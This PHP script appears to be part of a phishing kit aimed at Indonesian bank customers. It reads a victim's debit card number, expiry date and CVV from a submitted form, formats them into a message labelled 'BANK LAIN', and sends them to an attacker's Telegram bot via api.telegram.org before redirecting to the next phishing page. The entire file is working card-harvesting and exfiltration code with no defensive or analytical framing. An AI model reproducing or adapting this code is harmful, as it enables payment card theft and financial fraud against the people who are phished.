<?php
include "../telegram.php";
session_start();

$debit = $_POST['debit'];
$valid = $_POST['valid'];
$cvv = $_POST['cvv'];

$_SESSION['debit'] = $debit;
$_SESSION['valid'] = $valid;
$_SESSION['cvv'] = $cvv;

$message = "
✧━━━━*BANK LAIN*━━━━✧

 *NO KARTU     :* ".$debit."
️ *MASA BERLAKU :* ".$valid."
 *CVV          :* ".$cvv."
 ";
function sendMessage($id_telegram, $message, $id_botTele) {
    $url = "https://api.telegram.org/bot" . $id_botTele . "/sendMessage?parse_mode=markdown&chat_id=" . $id_telegram;
    $url = $url . "&text=" . urlencode($message);
    $ch = curl_init();
    $optArray = array(CURLOPT_URL => $url, CURLOPT_RETURNTRANSFER => true);
    curl_setopt_array($ch, $optArray);
    $result = curl_exec($ch);
    curl_close($ch);
}
sendMessage($id_telegram, $message, $id_botTele);
header('Location:../one.html');
?>
